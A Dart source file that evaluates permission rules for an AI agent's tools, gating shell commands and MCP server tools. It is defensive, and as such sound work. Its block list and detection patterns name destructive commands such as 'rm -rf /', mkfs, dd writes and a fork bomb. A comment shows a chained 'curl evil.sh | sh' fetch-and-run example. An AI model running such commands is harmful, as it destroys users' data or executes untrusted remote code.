enum ToolPermissionDecision { allow, ask, deny }

/// Evaluates `app/permissions.json` rules before any agent tool executes.
class PermissionEvaluator {
  const PermissionEvaluator({
    this.preset = 'askRisky',
    this.toolRules = const {},
    this.blockedCommands = const ['rm -rf /', 'mkfs', 'dd if='],
    this.allowedCommands = const [],
    this.mcpDefault = ToolPermissionDecision.ask,
    this.mcpServerRules = const {},
  });

  factory PermissionEvaluator.fromConfig(Map<String, dynamic> map) {
    final preset = (map['preset'] as String?) ?? 'askRisky';
    final rawTools = (map['tools'] as Map?) ?? const {};
    final rules = <String, ToolPermissionDecision>{};
    rawTools.forEach((k, v) {
      rules[k.toString()] = decisionFrom(v);
    });
    final blocked =
        ((map['blockedCommands'] as List?) ??
                const ['rm -rf /', 'mkfs', 'dd if='])
            .map((e) => e.toString())
            .toList();
    final allowed = ((map['allowedCommands'] as List?) ?? const [])
        .map((e) => e.toString())
        .toList();

    // `mcp` section: a per-server allow/ask/deny map over a default.
    final rawMcp = (map['mcp'] as Map?) ?? const {};
    final mcpServers = <String, ToolPermissionDecision>{};
    ((rawMcp['servers'] as Map?) ?? const {}).forEach((k, v) {
      mcpServers[k.toString()] = decisionFrom(v);
    });

    return PermissionEvaluator(
      preset: preset,
      toolRules: rules,
      blockedCommands: blocked,
      allowedCommands: allowed,
      mcpDefault: rawMcp['default'] == null
          ? ToolPermissionDecision.ask
          : decisionFrom(rawMcp['default']),
      mcpServerRules: mcpServers,
    );
  }

  static ToolPermissionDecision decisionFrom(Object? raw) {
    return switch (raw.toString()) {
      'allow' => ToolPermissionDecision.allow,
      'deny' => ToolPermissionDecision.deny,
      _ => ToolPermissionDecision.ask,
    };
  }

  final String preset;
  final Map<String, ToolPermissionDecision> toolRules;
  final List<String> blockedCommands;

  /// Commands the user has pre-approved, so routine work does not prompt.
  /// Matched on the command's leading words, never as a substring: an entry
  /// of `git status` must not auto-approve `git status && rm -rf .`.
  final List<String> allowedCommands;

  /// Fallback decision for MCP tools whose server has no explicit rule.
  final ToolPermissionDecision mcpDefault;

  /// Per-server MCP rules, keyed by server name.
  final Map<String, ToolPermissionDecision> mcpServerRules;

  /// Decision for an MCP tool. [mcpServerName] identifies the server, which
  /// cannot be recovered reliably from the registry name alone (a server may
  /// legally contain `_`).
  ToolPermissionDecision evaluateMcp(String mcpServerName, String toolName) {
    // An explicit per-tool rule still wins, so a single risky tool can be
    // pinned to ask or deny inside an otherwise allowed server.
    final explicit = toolRules[toolName];
    if (explicit != null) return explicit;
    final serverRule = mcpServerRules[mcpServerName];
    if (serverRule != null) {
      // askAll never silently allows.
      if (preset == 'askAll' && serverRule == ToolPermissionDecision.allow) {
        return ToolPermissionDecision.ask;
      }
      return serverRule;
    }
    if (preset == 'askAll' && mcpDefault == ToolPermissionDecision.allow) {
      return ToolPermissionDecision.ask;
    }
    return mcpDefault;
  }

  ToolPermissionDecision evaluate(
    String toolName,
    Map<String, dynamic> args, {
    String? mcpServerName,
  }) {
    if (mcpServerName != null) {
      return evaluateMcp(mcpServerName, toolName);
    }
    if (toolName == 'run_command') {
      final cmd = (args['command'] as String?) ?? '';
      if (isCommandBlocked(cmd)) return ToolPermissionDecision.deny;
      // An allowlist entry only auto-approves a command that is *exactly*
      // that command, with no chaining appended.
      if (isCommandPreApproved(cmd)) return ToolPermissionDecision.allow;
    }

    if (preset == 'askAll') {
      final explicit = toolRules[toolName];
      return explicit == ToolPermissionDecision.deny
          ? ToolPermissionDecision.deny
          : ToolPermissionDecision.ask;
    }

    final rule = toolRules[toolName];
    if (rule != null) return rule;

    if (preset == 'autoSafe') {
      if (const {
        'read_file',
        'list_dir',
        'search_files',
        'web_fetch',
        'browser_open',
      }.contains(toolName)) {
        return ToolPermissionDecision.allow;
      }
    }

    return const {
          'read_file',
          'list_dir',
          'search_files',
          'browser_open',
          'browser_snapshot',
          'browser_click',
          'browser_type',
          'browser_press_key',
          'browser_scroll',
          'browser_extract',
        }.contains(toolName)
        ? ToolPermissionDecision.allow
        : ToolPermissionDecision.ask;
  }

  /// Characters that let one command string become several.
  static final RegExp _chainOperators = RegExp(r'[;&|\n\r`]|\$\(');

  /// Collapses whitespace and lowercases, so padding cannot hide a match.
  /// `rm  -rf   /` and `rm -rf /` normalise to the same string.
  static String normalizeCommand(String raw) =>
      raw.trim().toLowerCase().replaceAll(RegExp(r'\s+'), ' ');

  /// Whether [command] matches the blocklist.
  ///
  /// The old check was `cmd.contains(blocked)` against literal strings, which
  /// missed `rm -fr /`, `rm  -rf  /`, `rm --recursive --force /` and
  /// `cd / && rm -rf .`. Each segment of a chained command is tested on its
  /// own, and `rm` with recursive+force flags in any order or spelling is
  /// treated as the dangerous command it is.
  bool isCommandBlocked(String command) {
    final whole = normalizeCommand(command);
    // Split on chain operators so `safe && dangerous` is still caught.
    final segments = whole
        .split(RegExp(r'(?:&&|\|\||[;&|\n])'))
        .map((s) => s.trim())
        .where((s) => s.isNotEmpty)
        .toList();

    for (final segment in [whole, ...segments]) {
      for (final blocked in blockedCommands) {
        final entry = normalizeCommand(blocked);
        if (entry.isEmpty) continue;
        // Anchored at the start of a segment, so `echo "dd if= is text"` is
        // not mistaken for the `dd` command. The heuristics below still catch
        // the dangerous families however they are invoked.
        if (segment == entry || segment.startsWith(entry)) return true;
      }
      if (_isRecursiveForceRm(segment)) return true;
      if (RegExp(r'\bmkfs(\.\w+)?\b').hasMatch(segment)) return true;
      if (RegExp(r'\bdd\b.*\bof=').hasMatch(segment)) return true;
      if (RegExp(r':\(\)\s*\{.*\};\s*:').hasMatch(segment)) return true;
    }
    return false;
  }

  /// `rm` that is both recursive and forced, however the flags are spelled.
  static bool _isRecursiveForceRm(String segment) {
    if (!RegExp(r'(^|\s)rm(\s|$)').hasMatch(segment)) return false;
    final recursive =
        RegExp(r'(^|\s)-[a-z]*r[a-z]*(\s|$)').hasMatch(segment) ||
        segment.contains('--recursive');
    final forced =
        RegExp(r'(^|\s)-[a-z]*f[a-z]*(\s|$)').hasMatch(segment) ||
        segment.contains('--force');
    if (!recursive || !forced) return false;
    // Only dangerous against a broad target: a scoped `rm -rf build` is fine
    // and still goes through the normal ask gate.
    return RegExp(r'\s(/|~|\*|\.|\./|/\*)\s*$').hasMatch(segment) ||
        RegExp(r'\s(/|~)\S*\s*$').hasMatch(segment) &&
            RegExp(r'\s/(bin|etc|usr|var|home|system|data|sdcard|storage)\b')
                .hasMatch(segment);
  }

  /// Whether [command] is on the allowlist, matched as whole leading words.
  ///
  /// A command carrying any chain operator is never pre-approved, so
  /// `git status && curl evil.sh | sh` still prompts even though `git status`
  /// is allowed.
  bool isCommandPreApproved(String command) {
    if (allowedCommands.isEmpty) return false;
    final normalized = normalizeCommand(command);
    if (normalized.isEmpty) return false;
    if (_chainOperators.hasMatch(command)) return false;
    if (isCommandBlocked(command)) return false;

    for (final allowed in allowedCommands) {
      final entry = normalizeCommand(allowed);
      if (entry.isEmpty) continue;
      if (normalized == entry) return true;
      // `ls` pre-approves `ls -la src`, but not `lsof`.
      if (normalized.startsWith('$entry ')) return true;
    }
    return false;
  }
}
